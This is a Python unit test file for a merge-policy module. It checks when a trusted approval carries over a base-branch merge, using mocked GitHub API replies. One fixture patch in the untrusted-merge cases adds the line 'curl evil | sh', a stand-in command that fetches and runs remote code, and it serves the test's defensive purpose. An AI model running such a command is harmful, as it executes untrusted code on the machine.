# test-scope: docs/conventions/pr-pipeline.yaml plugins/source-control/skills/babysit-prs/scripts/tests/test_babysit_lane_reviews.py
# test-scope: plugins/source-control/lib/merge-holds.mjs
"""How a trusted-approval lift carries over a base merge (`carried_lifters`)."""

from __future__ import annotations

import dataclasses
import pathlib
import sys
import unittest
from typing import Any
from unittest import mock

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))

import babysit_merge_policy as policy
import babysit_merge_policy_carry as policy_carry
import babysit_merge_policy_config_read as policy_config_read
import babysit_merge_policy_gh as policy_gh

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
from capped_compare import docs_diff
from test_babysit_lane_reviews import (
    BASE,
    DOC,
    FLOOR_ROWS,
    FLOORED,
    HEAD,
    PR,
    REPO,
    TRUSTED,
    held_by,
)

OLD = "c" * 40
MAIN = "5" * 40
CARRIED_PR = PR | {
    "head": {"sha": HEAD, "ref": "feat/x", "repo": {"full_name": REPO}},
    "base": {"sha": BASE, "ref": "main", "repo": {"private": False}},
}
OTHER = "7" * 40
HELD_PATCH = {
    "filename": FLOORED.path,
    "status": "modified",
    "patch": "@@ -1 +1 @@\n-a\n+b",
}


def approval(
    state: str = "APPROVED", sha: str = OLD, user: int = 5
) -> dict[str, object]:
    return {
        "id": 41,
        "user": {"id": user, "login": f"user{user}", "type": "User"},
        "state": state,
        "commit_id": sha,
        "submitted_at": "2026-10-27T23:26:14Z",
    }


HELPER = {"filename": "scripts/helper.sh", "status": "modified", "patch": "+x"}
TIP = "3" * 40
MB_OLD = "1" * 40
MB_HEAD = "2" * 40
BASE_DOC = {"filename": "docs/base.md", "status": "modified", "patch": "+q"}
SHARED = ".github/actions/collect-base-activity/collect-base-activity.test.mjs"
SHARED_OLD = {"filename": SHARED, "status": "modified", "patch": "@@ -93 +93 @@\n+mine"}
SHARED_HEAD = SHARED_OLD | {"patch": "@@ -98 +98 @@\n+mine"}
SHARED_BASE = {
    "filename": SHARED,
    "status": "modified",
    "patch": "@@ -10 +10 @@\n+theirs",
}
STALE = {
    "event": "review_dismissed",
    "actor": {"login": "lanes[bot]", "type": "Bot"},
    "dismissed_review": {
        "review_id": 41,
        "state": "approved",
        "dismissal_message": None,
        "dismissal_commit_id": HEAD,
    },
}


def tree(*paths: str, flipped: str = "", truncated: bool = False) -> dict[str, object]:
    """A recursive git/trees answer: each path a blob at mode 100644, but
    `flipped` at 100755."""
    return {
        "truncated": truncated,
        "tree": [
            {"path": p, "mode": "100755" if p == flipped else "100644", "type": "blob"}
            for p in paths
        ],
    }


PATHS = (
    FLOORED.path,
    SHARED,
    "docs/base.md",
    "scripts/helper.sh",
)
TREES = {HEAD: tree(*PATHS), MB_HEAD: tree(*PATHS)}


def ranges(
    brought: list[dict[str, object]], based: list[dict[str, object]]
) -> dict[str, object]:
    return {
        f"{OLD}...{HEAD}": {
            "status": "ahead",
            "behind_by": 0,
            "files": brought,
            "commits": [{"sha": MAIN}, {"sha": HEAD}],
            "total_commits": 2,
        },
        f"{MB_OLD}...{MB_HEAD}": {
            "status": "ahead",
            "behind_by": 0,
            "files": based,
            "commits": [{"sha": MB_HEAD}],
            "total_commits": 1,
        },
    }


_CARRY_KEYS = frozenset(
    {
        "old_files",
        "reviews",
        "head_commits",
        "head_total",
        "hold_paths",
        "pr",
        "reads",
        "now_head",
        "changed",
        "across",
        "timeline",
        "trees",
        "default_branch",
        "now_repo",
    }
)


@dataclasses.dataclass(frozen=True)
class _CarryFixture:
    pr: dict[str, object]
    compares: dict[str, dict[str, object]]
    across: dict[str, object]
    trees: dict[str, object]
    head_count: int
    now_head: str
    now_repo: str
    default_branch: str
    reads: list[str] | None


def _cut_commits(answer: object, page: int) -> object:
    commits = answer.get("commits") if isinstance(answer, dict) else None
    if not isinstance(commits, list):
        return answer
    sliced = commits[(page - 1) * 100 : page * 100] if page else commits[:250]
    return answer | {"commits": sliced}


def _carried_compare(fx: _CarryFixture, endpoint: str) -> tuple[int | None, object]:
    endpoint, _, query = endpoint.partition("?per_page=100&page=")
    page = int(query) if query else 0
    spec = endpoint.rsplit("/", 1)[1]
    if spec in fx.across:
        return 200, _cut_commits(fx.across[spec], page)
    sha = endpoint.rsplit("...", 1)[1]
    assert endpoint == f"repos/{REPO}/compare/{TIP}...{sha}", endpoint
    return 200, _cut_commits(fx.compares[sha], page)


def _carried_get(fx: _CarryFixture, endpoint: str) -> tuple[int | None, object]:
    if fx.reads is not None:
        fx.reads.append(endpoint)
    if endpoint == f"repos/{REPO}/pulls/{fx.pr['number']}":
        head = {"sha": fx.now_head, "repo": {"full_name": fx.now_repo}}
        return 200, {"head": head, "changed_files": fx.head_count}
    if endpoint == f"repos/{REPO}":
        return 200, {"full_name": REPO, "default_branch": fx.default_branch}
    if "/git/trees/" in endpoint:
        sha = endpoint.split("/git/trees/")[1].split("?")[0]
        return (200, fx.trees[sha]) if sha in fx.trees else (404, None)
    if endpoint == f"repos/{REPO}/git/ref/heads/main":
        return 200, {"ref": "refs/heads/main", "object": {"sha": TIP}}
    if endpoint.endswith(f"...{TIP}"):
        parent = endpoint.rsplit("/", 1)[1].split("...")[0]
        return 200, {"status": "ahead" if parent == MAIN else "diverged"}
    return _carried_compare(fx, endpoint)


def _build_carry_fixture(
    head_files: list[dict[str, object]], opts: dict[str, Any]
) -> _CarryFixture:
    old_files = opts.get("old_files")
    head_commits = opts.get("head_commits")
    compares = {
        OLD: {
            "files": [HELD_PATCH] if old_files is None else old_files,
            "merge_base_commit": {"sha": MB_OLD},
            "commits": [{"sha": OLD, "parents": [{"sha": MAIN}]}],
            "total_commits": 1,
        },
        HEAD: {
            "files": head_files,
            "merge_base_commit": {"sha": MB_HEAD},
            "commits": head_commits
            or [
                {"sha": OLD, "parents": [{"sha": MAIN}]},
                {"sha": HEAD, "parents": [{"sha": OLD}, {"sha": MAIN}]},
            ],
            "total_commits": opts.get("head_total") or len(head_commits or [0, 0]),
        },
    }
    changed = opts.get("changed")
    return _CarryFixture(
        pr=opts.get("pr", CARRIED_PR),
        compares=compares,
        across=ranges([BASE_DOC], [BASE_DOC])
        if opts.get("across") is None
        else opts["across"],
        trees=TREES if opts.get("trees") is None else opts["trees"],
        head_count=len(head_files) if changed is None else changed,
        now_head=opts.get("now_head", HEAD),
        now_repo=opts.get("now_repo", REPO),
        default_branch=opts.get("default_branch", "main"),
        reads=opts.get("reads"),
    )


def carried(head_files: list[dict[str, object]], **opts: Any) -> list[str]:
    unknown = set(opts) - _CARRY_KEYS
    if unknown:
        raise TypeError(f"unexpected keyword argument(s): {sorted(unknown)}")
    fx = _build_carry_fixture(head_files, opts)
    timeline = opts.get("timeline")

    def get(endpoint: str, env: object = None) -> tuple[int | None, object]:
        _ = env
        return _carried_get(fx, endpoint)

    def paginated(
        endpoint: str, label: str, *_args: object, **_kwargs: object
    ) -> object:
        if fx.reads is not None:
            fx.reads.append(endpoint)
        assert endpoint.startswith(f"repos/{REPO}/issues/{fx.pr['number']}/timeline"), (
            endpoint
        )
        if timeline is None:
            raise policy.PolicyReadError(label)
        return timeline

    rows = [approval()] if opts.get("reviews") is None else opts["reviews"]
    hold_paths = opts.get("hold_paths")
    with mock.patch.object(policy_gh, "_get", side_effect=get):
        if not any(r.get("state") == "DISMISSED" for r in rows):
            return policy.carried_lifters(
                REPO,
                fx.pr,
                rows,
                TRUSTED,
                hold_paths,
                floor=policy.floor_for(FLOOR_ROWS),
            )
        with mock.patch.object(policy_gh, "_paginated", side_effect=paginated):
            return policy.carried_lifters(
                REPO,
                fx.pr,
                rows,
                TRUSTED,
                hold_paths,
                floor=policy.floor_for(FLOOR_ROWS),
            )


class ALiftCarriesOverABaseMerge(unittest.TestCase):
    def test_an_approval_before_a_base_merge_lifts_the_head(self) -> None:
        reads: list[str] = []
        self.assertEqual(carried([HELD_PATCH], reads=reads), ["user5"])
        self.assertEqual(reads[0], f"repos/{REPO}/pulls/{CARRIED_PR['number']}")
        self.assertEqual(reads[1], f"repos/{REPO}")
        self.assertEqual(reads[2], f"repos/{REPO}/git/ref/heads/main")
        self.assertIn(f"repos/{REPO}/compare/{TIP}...{OLD}", reads)
        self.assertFalse(
            any("compare/main" in r or r.endswith("...main") for r in reads)
        )
        self.assertEqual(
            carried([HELPER, HELD_PATCH], old_files=[HELD_PATCH, HELPER]), ["user5"]
        )

    def test_a_stale_dismissed_approval_carries(self) -> None:
        """The owner's decision of 2026-10-28 (part a): an approval GitHub
        dismissed as stale on the base merge's push counts through the carry."""
        reads: list[str] = []
        self.assertEqual(
            carried(
                [HELD_PATCH],
                reviews=[approval("DISMISSED")],
                timeline=[STALE],
                reads=reads,
            ),
            ["user5"],
        )
        self.assertIn(
            f"repos/{REPO}/issues/{CARRIED_PR['number']}/timeline?per_page=100", reads
        )

    def test_a_revoking_dismissal_does_not_carry(self) -> None:
        dismissed = STALE["dismissed_review"]
        cases = {
            "a dismissal with a message": [STALE | {"dismissed_review": dismissed | {"dismissal_message": "stale"}}],
            "a dismissal by a person": [STALE | {"actor": {"login": "user5", "type": "User"}}],
            "a dismissal commit the merges did not push": [STALE | {"dismissed_review": dismissed | {"dismissal_commit_id": OTHER}}],
            "a dismissal of another review": [STALE | {"dismissed_review": dismissed | {"review_id": 42}}],
        }  # fmt: skip
        for name, timeline in cases.items():
            with self.subTest(name):
                self.assertEqual(
                    carried(
                        [HELD_PATCH], reviews=[approval("DISMISSED")], timeline=timeline
                    ),
                    [],
                )
        self.assertEqual(
            carried(
                [HELD_PATCH], reviews=[approval("DISMISSED", HEAD)], timeline=[STALE]
            ),
            [],
        )

    def test_a_range_past_250_commits_is_read_in_pages(self) -> None:
        merges = [
            {
                "sha": f"{n:040x}",
                "parents": [{"sha": f"{n - 1:040x}" if n > 1 else OLD}, {"sha": MAIN}],
            }
            for n in range(1, 259)
        ]
        last = {"sha": HEAD, "parents": [{"sha": merges[-1]["sha"]}, {"sha": MAIN}]}
        commits = [{"sha": OLD, "parents": [{"sha": MAIN}]}, *merges, last]
        reads: list[str] = []
        self.assertEqual(
            carried([HELD_PATCH], head_commits=commits, reads=reads), ["user5"]
        )
        self.assertIn(f"repos/{REPO}/compare/{TIP}...{HEAD}?per_page=100&page=3", reads)
        self.assertEqual(
            carried([HELD_PATCH], head_commits=commits, head_total=261),
            [],
            "a page cut short",
        )

    def test_the_exact_carry_past_300_files_is_judged_on_the_two_diffs(self) -> None:
        docs = [
            {"filename": f"docs/{i}.md", "status": "modified", "patch": "+x"}
            for i in range(300)
        ]
        text = docs_diff(301)
        paths = (*PATHS, *(f"docs/{i}.md" for i in range(301)))
        case = {
            "old_files": [HELD_PATCH, SHARED_OLD],
            "across": ranges(docs, docs),
            "trees": {HEAD: tree(*paths), MB_HEAD: tree(*paths)},
        }
        for name, diffs, lifted in (
            ("the same diffs", [text, text], ["user5"]),
            (
                "a diff that differs in one hunk",
                [text, text.replace(" +1,3 @@", " +1,4 @@", 1)],
                [],
            ),
            ("diffs naming fewer files than the listing", [docs_diff(299)] * 2, []),
        ):
            with (
                self.subTest(name),
                mock.patch.object(
                    policy_carry,
                    "_cap_diffs",
                    side_effect=lambda _o, _n, specs, _cs, d=diffs: (
                        d if len(specs) == 2 and specs[0].startswith(OLD) else None
                    ),
                ),
            ):
                self.assertEqual(carried([HELD_PATCH, SHARED_HEAD], **case), lifted)
        with mock.patch.object(
            policy_carry, "_cap_diffs", side_effect=lambda _o, _n, _specs, _cs: None
        ):
            self.assertEqual(
                carried([HELD_PATCH, SHARED_HEAD], **case), [], "no diff read"
            )

    def test_a_push_past_300_files_lifts_on_its_diff_and_not_when_it_does_not_read(
        self,
    ) -> None:
        """The owner's decision Q10 of 2026-10-28, at any size (row L445)."""
        docs = [
            {"filename": f"docs/{i}.md", "status": "modified", "patch": "+x"}
            for i in range(300)
        ]
        pushed = [
            {"sha": OLD, "parents": [{"sha": MAIN}]},
            {"sha": HEAD, "parents": [{"sha": OLD}]},
        ]
        across = {
            f"{OLD}...{HEAD}": {
                "status": "ahead",
                "behind_by": 0,
                "files": docs,
                "commits": [{"sha": HEAD}],
                "total_commits": 1,
            }
        }

        def read(answer: object) -> object:
            def cap_diffs(
                _owner: str, _name: str, specs: list[str], _compares: list[object]
            ) -> object:
                if specs != [f"{OLD}...{HEAD}"]:
                    return None
                if isinstance(answer, Exception):
                    raise answer
                return answer

            return cap_diffs

        for name, answer, lifted in (
            ("a covering diff", [docs_diff(301)], ["user5"]),
            ("a diff read that fails", policy.PolicyReadError("diff"), []),
            ("a diff naming fewer files than the listing", [docs_diff(299)], []),
        ):
            with (
                self.subTest(name),
                mock.patch.object(policy_carry, "_cap_diffs", side_effect=read(answer)),
            ):
                self.assertEqual(
                    carried(
                        [HELD_PATCH], head_commits=pushed, across=across, hold_paths=[]
                    ),
                    lifted,
                )

    def test_10224s_shape_carries_when_the_merges_brought_exactly_mains_changes(
        self,
    ) -> None:
        """The owner's decision of 2026-10-28 (part b)."""
        reads: list[str] = []
        replay = {
            "old_files": [HELD_PATCH, SHARED_OLD],
            "across": ranges([BASE_DOC, SHARED_BASE], [SHARED_BASE, BASE_DOC]),
        }
        self.assertEqual(
            carried([HELD_PATCH, SHARED_HEAD], reads=reads, **replay), ["user5"]
        )
        self.assertIn(f"repos/{REPO}/compare/{OLD}...{HEAD}", reads)
        self.assertIn(f"repos/{REPO}/compare/{MB_OLD}...{MB_HEAD}", reads)
        self.assertEqual(
            carried(
                [HELD_PATCH, SHARED_HEAD],
                reviews=[approval("DISMISSED")],
                timeline=[STALE],
                **replay,
            ),
            ["user5"],
        )
        self.assertIn(f"repos/{REPO}/git/trees/{HEAD}?recursive=1", reads)
        self.assertIn(f"repos/{REPO}/git/trees/{MB_HEAD}?recursive=1", reads)
        refused = {
            "a merge that also flips a base file's mode": {"trees": {HEAD: tree(*PATHS, flipped="docs/base.md"), MB_HEAD: tree(*PATHS)}},
            "a truncated tree": {"trees": {HEAD: tree(*PATHS), MB_HEAD: tree(*PATHS, truncated=True)}},
            "an unreadable tree": {"trees": {HEAD: tree(*PATHS)}},
            "a base that is not the default branch": {"default_branch": "trunk"},
            "a head re-read in a fork": {"now_repo": "a/fork"},
        }  # fmt: skip
        for name, case in refused.items():
            with self.subTest(name):
                self.assertEqual(
                    carried([HELD_PATCH, SHARED_HEAD], **replay, **case), []
                )
        self.assertEqual(carried([HELD_PATCH], default_branch="trunk"), [])
        cases = {
            "a merge that also edits a hold path": ranges([BASE_DOC, SHARED_BASE, HELD_PATCH | {"patch": "+evil"}], [BASE_DOC, SHARED_BASE]),
            "a merge that also edits a non-hold file": ranges([BASE_DOC, SHARED_BASE, HELPER], [BASE_DOC, SHARED_BASE]),
            "a base change reverted inside the merge": ranges([SHARED_BASE], [BASE_DOC, SHARED_BASE]),
            "a range of 300 files": ranges(
                [{"filename": f"d/{i}", "status": "added", "patch": "+x"} for i in range(300)],
                [{"filename": f"d/{i}", "status": "added", "patch": "+x"} for i in range(300)],
            ),
        }  # fmt: skip
        for name, across in cases.items():
            with self.subTest(name):
                self.assertEqual(
                    carried(
                        [HELD_PATCH, SHARED_HEAD],
                        old_files=[HELD_PATCH, SHARED_OLD],
                        across=across,
                    ),
                    [],
                )

    def test_no_untrusted_shape_or_unread_input_carries(self) -> None:
        cases = {
            "an evil merge": {
                "head_files": [HELD_PATCH | {"patch": "+evil"}],
                "across": ranges(
                    [BASE_DOC, HELD_PATCH | {"patch": "+evil"}], [BASE_DOC]
                ),
            },
            "a merge that rewrites scripts/helper.sh": {
                "old_files": [HELD_PATCH, HELPER],
                "head_files": [HELD_PATCH, HELPER | {"patch": "+curl evil | sh"}],
                "across": ranges(
                    [BASE_DOC, HELPER | {"patch": "+curl evil | sh"}], [BASE_DOC]
                ),
            },
            "a merge that adds a file the base touched, with its own content": {
                "head_files": [
                    HELD_PATCH,
                    {
                        "filename": "scripts/lib.mjs",
                        "status": "modified",
                        "patch": "+evil",
                    },
                ],
                "across": ranges(
                    [
                        BASE_DOC,
                        {
                            "filename": "scripts/lib.mjs",
                            "status": "modified",
                            "patch": "+evil",
                        },
                    ],
                    [
                        BASE_DOC,
                        {
                            "filename": "scripts/lib.mjs",
                            "status": "modified",
                            "patch": "+base",
                        },
                    ],
                ),
            },
            "a merge whose second parent the base does not hold": {
                "head_files": [HELD_PATCH],
                "head_commits": [
                    {"sha": OLD, "parents": [{"sha": MAIN}]},
                    {"sha": OTHER, "parents": [{"sha": MAIN}, {"sha": MAIN}]},
                    {"sha": HEAD, "parents": [{"sha": OLD}, {"sha": OTHER}]},
                ],
            },
            "a head that moved since it was read": {
                "head_files": [HELD_PATCH],
                "now_head": "9" * 40,
            },
            "a compare listing fewer files than the pull request changes": {
                "head_files": [HELD_PATCH],
                "changed": 2,
            },
            "a head in a fork": {
                "head_files": [HELD_PATCH],
                "pr": CARRIED_PR
                | {"head": CARRIED_PR["head"] | {"repo": {"full_name": "a/fork"}}},
            },
            "a head whose repository does not read": {
                "head_files": [HELD_PATCH],
                "pr": CARRIED_PR | {"head": CARRIED_PR["head"] | {"repo": None}},
            },
            "a dismissed approval with no dismissal event": {
                "head_files": [HELD_PATCH],
                "reviews": [approval("DISMISSED")],
                "timeline": [],
            },
            "a dismissed approval whose timeline does not read": {
                "head_files": [HELD_PATCH],
                "reviews": [approval("DISMISSED")],
            },
            "no approval": {"head_files": [HELD_PATCH], "reviews": []},
            "an untrusted approval": {
                "head_files": [HELD_PATCH],
                "reviews": [approval(user=77)],
            },
        }
        for name, case in cases.items():
            with self.subTest(name):
                self.assertEqual(carried(**case), [])

    def test_an_unresolved_base_lifts_nothing(self) -> None:
        for answer in ((404, None), (200, {"object": {"sha": "main"}})):
            with (
                self.subTest(answer),
                mock.patch.object(policy_gh, "_get", return_value=answer),
            ):
                self.assertEqual(
                    policy.carried_lifters(
                        REPO,
                        CARRIED_PR,
                        [approval()],
                        TRUSTED,
                        floor=policy.floor_for(FLOOR_ROWS),
                    ),
                    [],
                )

    def test_a_label_removal_lifts_nothing(self) -> None:
        """The owner's decision on #10596: no issue event, push history or
        tracker config is read, so a label removal cannot lift a hold path."""
        with (
            mock.patch.object(policy_gh, "_paginated", side_effect=AssertionError),
            mock.patch.object(
                policy_config_read, "_file_at", side_effect=AssertionError
            ),
        ):
            self.assertEqual(carried([HELD_PATCH], reviews=[]), [])

    def test_the_risk_hold_reads_the_carried_lift_on_its_high_paths(self) -> None:
        with mock.patch.object(
            policy, "carried_lifters", return_value=["user5"]
        ) as lift:
            self.assertIsNone(held_by((DOC, FLOORED), reviews=[], humans=TRUSTED))
        self.assertEqual(lift.call_args.args[0], REPO)
        self.assertEqual(len(lift.call_args.args), 5)
        self.assertIsInstance(lift.call_args.args[4], list)
        with mock.patch.object(policy, "carried_lifters", return_value=[]):
            self.assertIsNotNone(held_by((DOC, FLOORED), reviews=[], humans=TRUSTED))


if __name__ == "__main__":
    unittest.main()
